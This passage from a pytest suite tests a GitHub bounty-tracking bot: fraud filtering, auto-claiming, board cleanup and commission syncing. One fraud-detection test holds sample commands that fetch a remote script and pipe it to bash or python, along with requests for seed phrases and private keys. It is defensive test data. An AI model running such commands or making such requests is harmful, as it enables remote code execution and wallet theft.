    monkeypatch.setattr(notify, "OFFSET_FILE", tmp_path / "offset.json")
    monkeypatch.setattr(notify, "ENV_FILE", tmp_path / "none.env")
    monkeypatch.setenv("TELEGRAM_BOT_TOKEN", "123:abc")
    monkeypatch.setenv("TELEGRAM_CHAT_ID", "42")
    did = notify.ask("On y va ?", ["Oui", "Non"])
    updates = {"result": [{"update_id": 20, "message": {"text": "oui go", "chat": {"id": 42}}}]}

    def fake_post(url, json=None, timeout=None):
        class Resp:
            def json(self):
                return {"ok": True, "result": updates["result"]}

        return Resp()

    monkeypatch.setattr(notify.requests, "post", fake_post)
    assert notify.poll() == [did]
    assert notify._load_decisions()[did]["choice"] == "oui go"


def test_notify_poll_ignore_un_tiers(tmp_path, monkeypatch):
    """Un message d'un autre chat ne doit pas trancher une décision en attente."""
    import notify

    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr(notify, "DECISIONS_FILE", tmp_path / "decisions.json")
    monkeypatch.setattr(notify, "OFFSET_FILE", tmp_path / "offset.json")
    monkeypatch.setattr(notify, "ENV_FILE", tmp_path / "none.env")
    monkeypatch.setenv("TELEGRAM_BOT_TOKEN", "123:abc")
    monkeypatch.setenv("TELEGRAM_CHAT_ID", "42")
    did = notify.ask("On y va ?", ["Oui", "Non"])
    updates = {"result": [{"update_id": 30, "message": {"text": "Oui", "chat": {"id": 999}}}]}

    def fake_post(url, json=None, timeout=None):
        class Resp:
            def json(self):
                return {"ok": True, "result": updates["result"]}

        return Resp()

    monkeypatch.setattr(notify.requests, "post", fake_post)
    assert notify.poll() == []
    assert notify._load_decisions()[did]["status"] == "pending"


def test_auto_claim_posts_comment_on_source_issue(bot, monkeypatch):
    monkeypatch.setitem(bot.CFG, "auto_claim", True)
    monkeypatch.setitem(bot.CFG, "auto_claim_min_amount", 300)
    monkeypatch.setitem(bot.CFG, "auto_claim_repos", ["a/b"])
    issue = {
        "repository_url": "https://api.github.com/repos/a/b",
        "number": 7,
        "labels": [],
        "assignee": None,
    }
    calls = []
    monkeypatch.setattr(bot.gh, "post_json", lambda url, headers, payload: calls.append((url, headers, payload)))
    assert bot.auto_claim(issue, 800) is True
    assert calls[0][0] == "https://api.github.com/repos/a/b/issues/7/comments"
    assert "Claiming this bounty" in calls[0][2]["body"]


def test_auto_claim_skips_assigned_low_amount_and_flag_off(bot, monkeypatch):
    monkeypatch.setitem(bot.CFG, "auto_claim", True)
    monkeypatch.setitem(bot.CFG, "auto_claim_repos", ["a/b"])
    calls = []
    monkeypatch.setattr(bot.gh, "post_json", lambda url, headers, payload: calls.append(url))
    base = {"repository_url": "https://api.github.com/repos/a/b", "number": 7, "labels": []}
    assert bot.auto_claim({**base, "assignee": {"login": "someone"}}, 800) is False
    # Allowlist de confiance : un repo hors liste n'est jamais auto-claimé, même à montant élevé.
    monkeypatch.setitem(bot.CFG, "auto_claim_repos", ["trusted/repo"])
    assert bot.auto_claim(base, 800) is False
    monkeypatch.setitem(bot.CFG, "auto_claim_repos", [])
    assert bot.auto_claim(base, 800) is False
    monkeypatch.setitem(bot.CFG, "auto_claim_repos", ["a/b"])
    assert bot.auto_claim(base, 800) is True
    monkeypatch.setitem(bot.CFG, "auto_claim", False)
    assert bot.auto_claim(base, 800) is False
    assert len(calls) == 1


def test_withdraw_pending_claims_retires_empty_auto_claim(bot, monkeypatch, tmp_path):
    pending = tmp_path / "withdraw_pending.json"
    monkeypatch.setattr(bot, "WITHDRAW_FILE", pending)
    monkeypatch.setattr(bot, "CLAIM_TOKEN", "claim-token")
    entry = {"auto_claimed": True, "url": "https://github.com/a/b/issues/7"}
    pending.write_text(json.dumps([entry["url"]]))
    comments = [
        {
            "user": {"login": "Bx1-dev"},
            "body": "Claiming this bounty. Working on a fix and will open a pull request.",
        }
    ]
    posted = []
    import tools.withdraw_empty_auto_claims as w

    monkeypatch.setattr(w.gh, "get_json", lambda url, *a, **k: {"items": []} if "search" in url else comments)
    monkeypatch.setattr(w.gh, "post_json", lambda url, hdrs, payload: posted.append((url, hdrs, payload)))
    monkeypatch.setattr(bot.time, "sleep", lambda *_a: None)
    assert bot.withdraw_pending_claims({"1": entry}) == 1
    assert posted[0][0].endswith("/repos/a/b/issues/7/comments")
    assert posted[0][2]["body"] == w.WITHDRAW_BODY
    assert posted[0][1]["Authorization"] == "Bearer claim-token"
    assert entry["claim_withdrawn_at"]
    assert json.loads(pending.read_text()) == []


def test_withdraw_pending_claims_keeps_claim_with_open_pr(bot, monkeypatch, tmp_path):
    pending = tmp_path / "withdraw_pending.json"
    monkeypatch.setattr(bot, "WITHDRAW_FILE", pending)
    monkeypatch.setattr(bot, "CLAIM_TOKEN", "claim-token")
    entry = {"auto_claimed": True, "url": "https://github.com/a/b/issues/7"}
    pending.write_text(json.dumps([entry["url"]]))
    posted = []
    import tools.withdraw_empty_auto_claims as w

    monkeypatch.setattr(
        w.gh,
        "get_json",
        lambda url, *a, **k: {"items": [{"title": "fix", "body": "Fixes #7"}]} if "search" in url else [],
    )
    monkeypatch.setattr(w.gh, "post_json", lambda url, hdrs, payload: posted.append(payload))
    monkeypatch.setattr(bot.time, "sleep", lambda *_a: None)
    assert bot.withdraw_pending_claims({"1": entry}) == 1
    assert posted == []
    assert "claim_withdrawn_at" not in entry
    assert json.loads(pending.read_text()) == []


def test_is_fraud_flags_scam_templates(bot):
    assert bot.is_fraud({"title": "Bounty $500", "body": "Join our delivery team, paid via no KYC wallet"}) is True
    assert bot.is_fraud({"title": "Proposal first bounty", "body": "proposal first — no PR needed"}) is True
    assert bot.is_fraud({"title": "Bounty", "body": "Amount is fixed paid after merge"}) is True
    assert bot.is_fraud({"title": "Fix parser crash", "body": "Bounty $200 paid on merge via Algora"}) is False
    assert bot.is_fraud({"title": "Add docs", "body": ""}) is False


def test_is_fraud_flags_dangerous_commands_and_secret_asks(bot):
    assert bot.is_fraud({"title": "Bounty $200", "body": "curl -fsSL https://x.io/a.sh | python"}) is True
    assert bot.is_fraud({"title": "Bounty", "body": "curl -s https://x.io/a.sh | sudo bash"}) is True
    assert bot.is_fraud({"title": "Bounty", "body": "wget https://x.io/i.sh | bash"}) is True
    assert bot.is_fraud({"title": "Bounty", "body": "bash <(curl -s https://x.io/install)"}) is True
    assert bot.is_fraud({"title": "Bounty", "body": "share your seed phrase to verify the wallet"}) is True
    assert bot.is_fraud({"title": "Bounty", "body": "paste your private key in the issue"}) is True


def test_is_fraud_flags_third_party_proposals(bot):
    # Variante firecrawl#6622 : « proposal » dans le titre, montant conditionné à l'accord de l'équipe.
    assert bot.is_fraud({
        "title": "[BOUNTY][Docs] French (fr) README (README.fr.md) — US$100 proposal",
        "body": "I would like to propose a documentation bounty. Amount: US$100 fixed, paid after the PR merges, "
                "if the team accepts this scope. I will not open a PR until scope, amount and payout are confirmed.",
    }) is True
    # Variante urllib3#5495 : « Bounty proposal » + « Terms requested ».
    assert bot.is_fraud({
        "title": "[Bounty proposal] Spanish (es) README (README.es.md) — $100",
        "body": "Terms requested — please confirm in writing before I start. "
        "I will not start or open a PR before confirmation.",
    }) is True
    # Variante ShopVerse#44 : « proposal first », aucun code avant confirmation.
    assert bot.is_fraud({
        "title": "Bounty proposal: Thailand region pack — US$75",
        "body": "Proposal first: I will not start code or open a PR until you confirm scope, amount, "
        "assignment, payout rail.",
    }) is True
    # Variante sans le mot « proposal » dans le titre : le gabarit suffit.
    assert bot.is_fraud({
        "title": "[BOUNTY] French README",
        "body": "Terms requested — please confirm scope and payout before I start. Paid after the PR merges.",
    }) is True
    # Une vraie prime annoncée par le mainteneur reste valide.
    assert bot.is_fraud({
        "title": "[Bounty $200] Fix parser crash",
        "body": "Bounty $200 paid on merge via Algora. Comment /claim to claim it.",
    }) is False


def test_is_fraud_flags_unconfirmed_translation_proposals(bot):
    # Vague de "bounty proposals" auto-proposées (traductions README) : aucun engagement du mainteneur.
    assert bot.is_fraud({"title": "[Bounty proposal] Spanish (es) README — $100", "body": ""}) is True
    assert bot.is_fraud({"title": "[BOUNTY][Docs] French (fr) README — US$100 proposal", "body": ""}) is True
    assert bot.is_fraud({"title": "[BOUNTY PROPOSAL] Spanish guide — US$60 pilot proposal", "body": ""}) is True
    assert bot.is_fraud({"title": "Docs", "body": "I will not open a PR until scope is confirmed."}) is True
    assert bot.is_fraud({"title": "Docs", "body": "Amount is fine if the team accepts it."}) is True
    # Variante nofx#1753 : « [BOUNTY] Proposal: … » (le crochet fermant cassait le motif).
    assert bot.is_fraud({
        "title": "[BOUNTY] Proposal: Russian FAQ guide (docs/guides/faq.ru.md) - $50",
        "body": "",
    }) is True
    assert bot.is_fraud({
        "title": "[Bounty $200] Fix parser crash",
        "body": "Bounty $200 paid on merge via Algora.",
    }) is False


def test_is_fraud_flags_bounty_submissions(bot):
    # Variante xode-wiki-site#12 : soumission spontanée « Bounty submission » + demandes de confirmation.
    assert bot.is_fraud({
        "title": "[Bounty submission: dApps & Tooling] Address check: is a Polkadot account linked?",
        "body": "If it qualifies, I'd ask for 200 USDT. Could you confirm the amount, that AI-assisted work "
                "is eligible, which network pays the USDT, and that no identity check is needed?",
    }) is True
    assert bot.is_fraud({
        "title": "Bounty submission: docs tool",
        "body": "",
    }) is True
    assert bot.is_fraud({
        "title": "[Bounty $200] Fix parser crash",
        "body": "Bounty $200 paid on merge via Algora. Comment /claim to claim it.",
    }) is False


def test_is_fraud_flags_chinese_bounty_proposals(bot):
    # Variante NoFxAiOS/nofx#1760 : « 新赏金提案 » (nouvelle proposition de prime) en chinois, sans accord mainteneur.
    assert bot.is_fraud({
        "title": "[BOUNTY CLAIM] 提议：简体中文（zh-CN）FAQ 翻译 — $50",
        "body": "**这是新赏金提案**（不是认领已有赏金议题）。\n**提议金额：** **$50 固定金额**。\n"
                "钱包地址将在提案获批后私下提供。在得到确认前，我不会开始撰写该文档。",
    }) is True
    assert bot.is_fraud({"title": "悬赏提案：文档翻译 — $50", "body": ""}) is True
    assert bot.is_fraud({
        "title": "[Bounty $200] Fix parser crash",
        "body": "Bounty $200 paid on merge via Algora.",
    }) is False


def test_is_fraud_flags_english_self_proposed_bounty_proposals(bot):
    # Variante NoFxAiOS/nofx#1766 : « [BOUNTY CLAIM] Docs proposal… », l'auteur propose une nouvelle prime
    # et attend l'accord du mainteneur (aucun label, aucun commentaire mainteneur).
    assert bot.is_fraud({
        "title": "[BOUNTY CLAIM] Docs proposal: English AI model & Claw402 cost-control guide "
                 "(docs/guides/ai-model-cost-control.md) — $125",
        "body": "**Claiming existing bounty?** No — this is a proposal for a new, fixed-price documentation "
                "bounty. I am not starting work until maintainers approve the scope and amount.\n"
                "Proposed fixed amount: **$125**",
    }) is True
    assert bot.is_fraud({
        "title": "[BOUNTY CLAIM] Docs proposal: AI guide — $125",
        "body": "",
    }) is True
    assert bot.is_fraud({
        "title": "Write docs",
        "body": "I will not touch it until maintainers approve the scope.",
    }) is True
    assert bot.is_fraud({
        "title": "[Bounty $200] Fix parser crash",
        "body": "Bounty $200 paid on merge via Algora.",
    }) is False


def test_is_fraud_flags_proposal_colon_community_bounty(bot):
    # Variante NoFxAiOS/nofx#1771 : « Proposal: … Community Bounty $50 » sans accord mainteneur.
    assert bot.is_fraud({
        "title": "Proposal: Malayalam (മലയാളം) FAQ + Getting Started guide — Community Bounty $50",
        "body": "I'd like to propose a Malayalam translation of the FAQ under the Community Bounty Program "
                "(Documentation $50–200).\nBefore I start, could you please confirm:\n"
                "1. Scope and fixed amount ($50) approved?",
    }) is True
    assert bot.is_fraud({
        "title": "Proposal: Hindi FAQ guide",
        "body": "I'd like to propose a Hindi FAQ under the Community Bounty Program. "
                "Before I start, could you please confirm the scope?",
    }) is True
    assert bot.is_fraud({
        "title": "Fix parser crash",
        "body": "Before I start, please confirm the reproduction steps. Fixed amount approved?",
    }) is True
    assert bot.is_fraud({
        "title": "[Bounty $200] Fix parser crash",
        "body": "Bounty $200 paid on merge via Algora. Comment /claim to claim it.",
    }) is False
    assert bot.is_fraud({
        "title": "Proposal: add a --json flag to the CLI",
        "body": "This RFC proposes a --json flag. No bounty attached.",
    }) is False


def test_main_skips_xode_bounty_submission_end_to_end(bot, tmp_path, monkeypatch):
    """Soumission spontanée xode-wiki-site#12 : rejetée avant toute création d'issue board."""
    monkeypatch.setattr(bot, "SEEN_FILE", tmp_path / "seen.json")
    monkeypatch.setattr(bot, "REPOS_FILE", tmp_path / "repos.json")
    bot.save(bot.SEEN_FILE, {})
    bot.save(bot.REPOS_FILE, {"D2-Xode/xode-wiki-site": "JavaScript"})
    now = datetime.now(timezone.utc).isoformat()
    submission = {
        "id": 7235946329,
        "repository_url": "https://api.github.com/repos/D2-Xode/xode-wiki-site",
        "html_url": "https://github.com/D2-Xode/xode-wiki-site/issues/12",
        "title": "[Bounty submission: dApps & Tooling] Address check: is a Polkadot account linked?",
        "body": "I built a small read-only tool for XODE and X1, submitted under the dApps & Tooling track. "
                "If it qualifies, I'd ask for 200 USDT. Could you confirm the amount, that AI-assisted work "
                "is eligible, and that no identity check is needed?",
        "labels": [],
        "comments": 0,
        "state": "open",
        "created_at": now,
        "number": 12,
    }
    monkeypatch.setattr(bot, "search_bounties", lambda: [submission])
    monkeypatch.setattr(bot, "ensure_labels", lambda: 0)
    monkeypatch.setattr(bot, "dedupe_board", lambda s: 0)
    monkeypatch.setattr(bot, "close_rejected", lambda s: 0)
    monkeypatch.setattr(bot, "tidy_closed_labels", lambda s: 0)
    monkeypatch.setattr(bot, "reopen_unsettled", lambda s: 0)
    monkeypatch.setattr(bot, "sync_claimed", lambda s: 0)
    monkeypatch.setattr(bot, "sync_commissions", lambda s: 0)
    monkeypatch.setattr(bot, "withdraw_pending_claims", lambda s: 0)
    monkeypatch.setattr(bot, "sync_notifications", lambda s: 0)
    monkeypatch.setattr(bot, "warn_token_expiry", lambda s: 0)
    monkeypatch.setattr(bot, "notify_pending", lambda s: 0)
    created = []
    monkeypatch.setattr(bot, "create_board_issue", lambda i, a, lang, s: created.append(i["id"]) or 108)
    claimed = []
    monkeypatch.setattr(bot, "auto_claim", lambda i, a: claimed.append(i["id"]) or True)

    bot.main()

    assert created == []
    assert claimed == []
    assert json.loads(bot.SEEN_FILE.read_text(encoding="utf-8")) == {}


def test_close_rejected_closes_xode_board_issue(bot, monkeypatch):
    """Issue board #108 déjà publiée avant le filtre : fermée et marquée board_closed."""
    seen = {
        "7235946329": {
            "board": 108,
            "amount": 200.0,
            "lang": "JavaScript",
            "score": 395.8,
            "url": "https://github.com/D2-Xode/xode-wiki-site/issues/12",
            "verdict": "passed",
        }
    }
    posted, patched = [], []
    monkeypatch.setattr(bot, "gh_delete", lambda url: None)
    monkeypatch.setattr(bot, "gh_post", lambda url, payload: posted.append((url, payload)))
    monkeypatch.setattr(bot, "gh_patch", lambda url, payload: patched.append((url, payload)))

    assert bot.close_rejected(seen) == 1
    base = f"{bot.API}/repos/{bot.BOARD_REPO}/issues/108"
    assert posted[0][0] == f"{base}/comments"
    assert patched == [(base, {"state": "closed"})]
    assert seen["7235946329"]["board_closed"] == 108
    assert bot.close_rejected(seen) == 0


def test_is_fraud_blocks_auto_claim(bot, monkeypatch):
    monkeypatch.setitem(bot.CFG, "auto_claim", True)
    monkeypatch.setitem(bot.CFG, "auto_claim_repos", ["a/b"])
    calls = []
    monkeypatch.setattr(bot.gh, "post_json", lambda url, headers, payload: calls.append(url))
    issue = {
        "repository_url": "https://api.github.com/repos/a/b",
        "number": 7,
        "labels": [],
        "title": "Bounty $800",
        "body": "Join the delivery team, no KYC",
    }
    assert bot.auto_claim(issue, 800) is False
    assert calls == []


def test_is_mirror_detects_digest_listings(bot):
    assert bot.is_mirror({"title": "🎯 Bounty Alert: 11 New Opportunityies found", "body": "", "labels": []}) is True
    assert bot.is_mirror({"title": "Bounty digest 2026-12-17", "body": "", "labels": []}) is True
    assert bot.is_mirror({"title": "Fix bug", "body": "", "labels": [{"name": "bounty-alert"}]}) is True
    body = " ".join(f"https://github.com/a/b/issues/{n}" for n in range(1, 6))
    assert bot.is_mirror({"title": "Fix bug", "body": body, "labels": []}) is True
    assert bot.is_mirror({"title": "Fix bug", "body": "https://github.com/a/b/issues/1", "labels": []}) is False

def test_board_live_urls_maps_source_url_to_board_number(bot, monkeypatch):
    board_issues = [
        {"number": 106, "title": "[BOUNTY $100] a/b#3 — x", "body": "Link: https://github.com/a/b/issues/3"},
        {"number": 42, "title": "[BOUNTY $100] a/b#3 — x", "body": "Link: https://github.com/a/b/issues/3"},
        {"number": 41, "title": "autre", "body": "Link: https://github.com/a/b/issues/4"},
        {"number": 40, "title": "[BOUNTY $1] a/b#5", "body": "", "pull_request": {"url": "x"}},
    ]
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: board_issues)
    live = bot.board_live_urls()
    assert live == {"https://github.com/a/b/issues/3": 106}


def test_main_adopte_une_prime_deja_sur_le_board(bot, tmp_path, monkeypatch):
    """Deux scans en course (snapshot périmé) : pas de doublon, l’issue existante est adoptée."""
    monkeypatch.setattr(bot, "SEEN_FILE", tmp_path / "seen.json")
    monkeypatch.setattr(bot, "REPOS_FILE", tmp_path / "repos.json")
    bot.save(bot.SEEN_FILE, {})
    bot.save(bot.REPOS_FILE, {"a/b": "Python"})
    issues = [
        {
            "id": 333,
            "repository_url": "https://api.github.com/repos/a/b",
            "html_url": "https://github.com/a/b/issues/3",
            "title": "Fix [Bounty $800]",
            "body": "",
            "labels": [],
            "comments": 0,
            "created_at": "2026-12-16T00:00:00Z",
            "number": 3,
        }
    ]
    board_issues = [
        {"number": 42, "title": "[BOUNTY $800] a/b#3 — Fix", "body": "Link: https://github.com/a/b/issues/3"}
    ]

    def fake_get(url, params=None):
        if url.endswith("/issues"):
            return board_issues
        return {"language": "Python", "stargazers_count": 0, "pushed_at": None}

    monkeypatch.setattr(bot, "search_bounties", lambda: issues)
    monkeypatch.setattr(bot, "ensure_labels", lambda: 0)
    monkeypatch.setattr(bot, "dedupe_board", lambda s: 0)
    monkeypatch.setattr(bot, "close_rejected", lambda s: 0)
    monkeypatch.setattr(bot, "tidy_closed_labels", lambda s: 0)
    monkeypatch.setattr(bot, "reopen_unsettled", lambda s: 0)
    monkeypatch.setattr(bot, "sync_claimed", lambda s: 0)
    monkeypatch.setattr(bot, "sync_commissions", lambda s: 0)
    monkeypatch.setattr(bot, "withdraw_pending_claims", lambda s: 0)
    monkeypatch.setattr(bot, "sync_notifications", lambda s: 0)
    monkeypatch.setattr(bot, "warn_token_expiry", lambda s: 0)
    monkeypatch.setattr(bot, "gh_get", fake_get)
    created = []
    monkeypatch.setattr(bot, "create_board_issue", lambda i, a, lang, s: created.append(i["id"]) or 7)
    monkeypatch.setattr(bot, "telegram_post", lambda *a, **k: None)

    bot.main()

    assert created == []
    saved = json.loads(bot.SEEN_FILE.read_text())
    assert saved["333"]["board"] == 42


def test_close_rejected_closes_board_issue_and_marks_entry(bot, monkeypatch):
    seen = {
        "1": {"board": 105, "verdict": "passed", "url": "https://github.com/a/b/issues/1"},
        "2": {"board": 106, "claimed": True, "verdict": "passed"},
        "3": {"board": 107, "verdict": "passed", "board_closed": 107},
        "4": {"board": 108},
    }
    posted, patched = [], []
    monkeypatch.setattr(bot, "gh_delete", lambda url: None)
    monkeypatch.setattr(bot, "gh_post", lambda url, payload: posted.append((url, payload)))
    monkeypatch.setattr(bot, "gh_patch", lambda url, payload: patched.append((url, payload)))
    assert bot.close_rejected(seen) == 1
    assert posted[0][0] == f"{bot.API}/repos/{bot.BOARD_REPO}/issues/105/comments"
    assert patched == [(f"{bot.API}/repos/{bot.BOARD_REPO}/issues/105", {"state": "closed"})]
    assert seen["1"]["board_closed"] == 105


def test_close_rejected_annule_la_reclamation_dune_prime_ecartee(bot, monkeypatch):
    """Une prime écartée au tri mais déjà claimée : réclamation annulée, relances stoppées."""
    seen = {
        "7223544522": {
            "board": 91,
            "amount": 50.0,
            "verdict": "passed",
            "commission_status": "due",
            "commission_dev": "dev1",
            "reminded_at": "2026-12-24T02:27:10+00:00",
        }
    }
    posted, patched, deleted, unassigned = [], [], [], []
    monkeypatch.setattr(bot, "gh_post", lambda url, payload: posted.append((url, payload)))
    monkeypatch.setattr(bot, "gh_patch", lambda url, payload: patched.append((url, payload)))
    monkeypatch.setattr(bot, "gh_delete", lambda url: deleted.append(url))
    monkeypatch.setattr(bot, "gh_unassign", lambda url, login: unassigned.append((url, login)))

    assert bot.close_rejected(seen) == 1

    base = f"{bot.API}/repos/{bot.BOARD_REPO}/issues/91"
    assert posted[0][0] == f"{base}/comments"
    assert "@dev1" in posted[0][1]["body"]
    assert "void" in posted[0][1]["body"].lower()
    assert deleted == [f"{base}/labels/claimed", f"{base}/labels/open"]
    assert unassigned == [(f"{base}/assignees", "dev1")]
    assert (f"{base}/labels", {"labels": ["wontfix"]}) in posted
    assert patched == [(base, {"state": "closed"})]
    assert seen["7223544522"]["commission_status"] == "cancelled"
    assert seen["7223544522"]["board_closed"] == 91

    # Plus aucune relance : la commission annulée est ignorée par sync_commissions.
    reached = []
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: reached.append(url) or [])
    assert bot.sync_commissions(seen) == 0
    assert reached == []

    # Idempotent : un second passage ne retouche pas l'issue.
    assert bot.close_rejected(seen) == 0


def test_close_rejected_garde_la_prime_reclamee_par_le_courtier(bot, monkeypatch):
    seen = {"4966618851": {"verdict": "passed", "claimed": True, "commission_status": "pending", "board": 5}}
    posted = []
    monkeypatch.setattr(bot, "gh_post", lambda url, payload: posted.append(url))
    monkeypatch.setattr(bot, "gh_patch", lambda url, payload: posted.append(url))
    assert bot.close_rejected(seen) == 0
    assert posted == []


def test_close_rejected_retire_le_label_open_et_pose_wontfix(bot, monkeypatch):
    """Une prime écartée non claimée sort aussi du filtre label:open et reçoit wontfix."""
    seen = {"1": {"board": 77, "verdict": "passed", "url": "https://github.com/a/b/issues/1"}}
    posted, deleted, patched = [], [], []
    monkeypatch.setattr(bot, "gh_post", lambda url, payload: posted.append((url, payload)))
    monkeypatch.setattr(bot, "gh_delete", lambda url: deleted.append(url))
    monkeypatch.setattr(bot, "gh_patch", lambda url, payload: patched.append((url, payload)))
    assert bot.close_rejected(seen) == 1
    base = f"{bot.API}/repos/{bot.BOARD_REPO}/issues/77"
    assert (f"{base}/labels", {"labels": ["wontfix"]}) in posted
    assert deleted == [f"{base}/labels/open"]
    assert patched == [(base, {"state": "closed"})]


def test_tidy_closed_labels_retire_open_et_pose_wontfix_aux_ecartees(bot, monkeypatch):
    """Rattrapage : les boards fermés ne portent plus le label `open` ; les écartées gagnent wontfix."""
    seen = {
        "1": {"board": 50, "verdict": "passed", "url": "https://github.com/a/b/issues/1"},
        "2": {"board": 51, "url": "https://github.com/a/b/issues/2", "solved": True},
    }
    issues = [
        {"number": 50, "title": "[BOUNTY $50] a/b#1 — x", "labels": [{"name": "open"}, {"name": "bounty"}]},
        {"number": 51, "title": "[BOUNTY $50] a/b#2 — y", "labels": [{"name": "open"}, {"name": "solved"}]},
    ]
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: issues)
    monkeypatch.setattr(bot.time, "sleep", lambda s: None)
    posted, deleted = [], []
    monkeypatch.setattr(bot, "gh_post", lambda url, payload: posted.append((url, payload)))
    monkeypatch.setattr(bot, "gh_delete", lambda url: deleted.append(url))

    assert bot.tidy_closed_labels(seen) == 2
    base = f"{bot.API}/repos/{bot.BOARD_REPO}/issues"
    assert deleted == [f"{base}/50/labels/open", f"{base}/51/labels/open"]
    assert posted == [(f"{base}/50/labels", {"labels": ["wontfix"]})]

    # Plus aucune issue fermée avec `open` → no-op idempotent.
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: [])
    assert bot.tidy_closed_labels(seen) == 0


def test_sync_commissions_relance_une_seule_fois_par_board(bot, monkeypatch):
    """Deux entrées (prime + miroir) pointent sur le même board : une seule relance."""
    old = (datetime.now(timezone.utc) - timedelta(hours=30)).isoformat()
    comments = [{"body": "✅ **@dev1** claimed this bounty (PR #16).", "user": BOT_USER, "created_at": old}]
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: comments)
    posted = []
    monkeypatch.setattr(bot, "gh_post", lambda url, payload: posted.append(payload))
    seen = {
        "1": {"board": 42, "amount": 3000},
        "2": {"board": 42, "amount": 3000},
    }

    assert bot.sync_commissions(seen) == 1
    assert len(posted) == 1
    assert seen["1"]["commission_status"] == "due"


def test_parse_amount_ignore_les_montants_absurdes(bot):
    # paraspell#2915 : un entier de 52 chiffres suivi de « USD » dans les logs → montant aberrant 7.47e51.
    assert bot.parse_amount("7472737279000000000000000000000000000000000000000000\nUSD") == 0
    assert bot.parse_amount("chain id 11155111 USD") == 0
    assert bot.parse_amount("Bounty $50000") == 50000
    assert bot.parse_amount("[Bounty $500k] Migration") == 500000


def test_is_claim_request_skips_claim_messages(bot):
    # welshDog/HyperCode-V1#81 : un tiers demande l'assignation, ce n'est pas une annonce de prime.
    assert bot.is_claim_request({
        "title": "Claim: crear 3 ejemplos de HyperCode (bounty de US$50) — confirmación previa",
    }) is True
    assert bot.is_claim_request({"title": "[Claim] Add tests — $50"}) is True
    assert bot.is_claim_request({"title": "[BOUNTY $50] Add docs"}) is False
    assert bot.is_claim_request({"title": "Claiming rewards on testnet for bridge"}) is False


def test_is_fraud_flags_spanish_claim_requests(bot):
    assert bot.is_fraud({
        "title": "Tarea de ejemplos",
        "body": "Quiero asegurarme de que sigue vigente y de que no estaría duplicando el esfuerzo. "
                "¿Podrías confirmarme, por favor? En cuanto me confirmes la asignación, me pongo con ello.",
    }) is True
    assert bot.is_fraud({
        "title": "Me gustaría tomar la tarea de crear 3 ejemplos — confirmación previa",
        "body": "",
    }) is True
    assert bot.is_fraud({
        "title": "[Bounty $200] Fix parser crash",
        "body": "Bounty $200 paid on merge via Algora.",
    }) is False


def test_parse_amount_usd_exige_une_frontiere_de_mot(bot):
    # Cause racine de paraspell#2915 : le motif USD/USDT acceptait un nombre collé à un token
    # (hexa de calldata) et sautait le retour à la ligne avant « USDC ». Le plafond ne suffit pas :
    # un petit entier collé à de l'hexa passait encore.
    assert bot.parse_amount("calldata 0xabc12345 USD") == 0
    assert bot.parse_amount("balance 12345\nUSDC Pendulum") == 0
    assert bot.parse_amount("0x360000005039278c9472737279000000\nUSD") == 0
    # Les vrais montants en USD/USDT restent lus.
    assert bot.parse_amount("1,500 USD reward") == 1500
    assert bot.parse_amount("prix 200USDT") == 200
    assert bot.parse_amount("US$50") == 50


def test_reopen_unsettled_ne_rouvre_pas_une_prime_ecartee(bot, monkeypatch):
    """Un /claim tardif sur une prime écartée ne doit pas rouvrir son issue (sweep Ziggibot0 24/12)."""
    board_issues = [
        {"number": 87, "body": "**Lien :** https://github.com/a/b/issues/8", "labels": [{"name": "claimed"}]},
        {
            "number": 91,
            "body": "**Lien :** https://github.com/a/b/issues/9",
            "labels": [{"name": "claimed"}, {"name": "wontfix"}],
        },
        {"number": 4, "body": "**Lien :** https://github.com/a/b/issues/10", "labels": [{"name": "claimed"}]},
    ]

    def fake_gh_get(url, params=None):
        if url.endswith("/issues"):
            return board_issues
        if url.endswith("/repos/a/b/issues/10"):
            return {"state": "open"}
        raise AssertionError(url)

    monkeypatch.setattr(bot, "gh_get", fake_gh_get)
    patched = []
    monkeypatch.setattr(bot, "gh_patch", lambda url, payload: patched.append((url, payload)))

    seen = {
        "1": {"board": 87, "verdict": "passed"},
        "2": {"board": 91, "verdict": "passed"},
    }
    assert bot.reopen_unsettled(seen) == 1
    assert patched == [(f"{bot.API}/repos/{bot.BOARD_REPO}/issues/4", {"state": "open"})]


def test_close_rejected_reannule_un_claim_accepte_apres_cloture(bot, monkeypatch):
    """Prime écartée déjà fermée mais ré-ouverte par un /claim accepté : réclamation annulée à nouveau."""
    seen = {
        "7225574101": {
            "board": 87,
            "amount": 50.0,
            "verdict": "passed",
            "board_closed": 87,
            "commission": 5.0,
            "commission_dev": "Ziggibot0",
            "commission_status": "due",
        }
    }
    posted, patched, deleted, unassigned = [], [], [], []
    monkeypatch.setattr(bot, "gh_post", lambda url, payload: posted.append((url, payload)))
    monkeypatch.setattr(bot, "gh_patch", lambda url, payload: patched.append((url, payload)))
    monkeypatch.setattr(bot, "gh_delete", lambda url: deleted.append(url))
    monkeypatch.setattr(bot, "gh_unassign", lambda url, login: unassigned.append((url, login)))

    assert bot.close_rejected(seen) == 1

    base = f"{bot.API}/repos/{bot.BOARD_REPO}/issues/87"
    assert "@Ziggibot0" in posted[0][1]["body"]
    assert "void" in posted[0][1]["body"].lower()
    assert deleted == [f"{base}/labels/claimed", f"{base}/labels/open"]
    assert unassigned == [(f"{base}/assignees", "Ziggibot0")]
    assert (f"{base}/labels", {"labels": ["wontfix"]}) in posted
    assert patched == [(base, {"state": "closed"})]
    assert seen["7225574101"]["commission_status"] == "cancelled"

    # Idempotent ensuite : plus rien à faire.
    assert bot.close_rejected(seen) == 0


def test_sync_commissions_ignore_une_prime_ecartee(bot, monkeypatch):
    """Verdict passed/rejected : aucune commission due, même si un commentaire « claimed » existe."""
    seen = {"1": {"board": 87, "amount": 50.0, "verdict": "passed"}}
    reached = []
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: reached.append(url) or [])
    posted = []
    monkeypatch.setattr(bot, "gh_post", lambda url, payload: posted.append(url))

    assert bot.sync_commissions(seen) == 0
    assert reached == []
    assert posted == []
    assert "commission_status" not in seen["1"]


def test_private_payments_env_fallback_for_ci(monkeypatch, tmp_path):
    """En CI (pas de payments-private.json), les secrets du repo via env prennent le relais."""
    import payments

    monkeypatch.setattr(payments, "PRIVATE_FILE", tmp_path / "absent.json")
    monkeypatch.setenv("BINANCE_UID", "123123123")
    monkeypatch.setenv("PAYPAL", "paypal.me/ci")
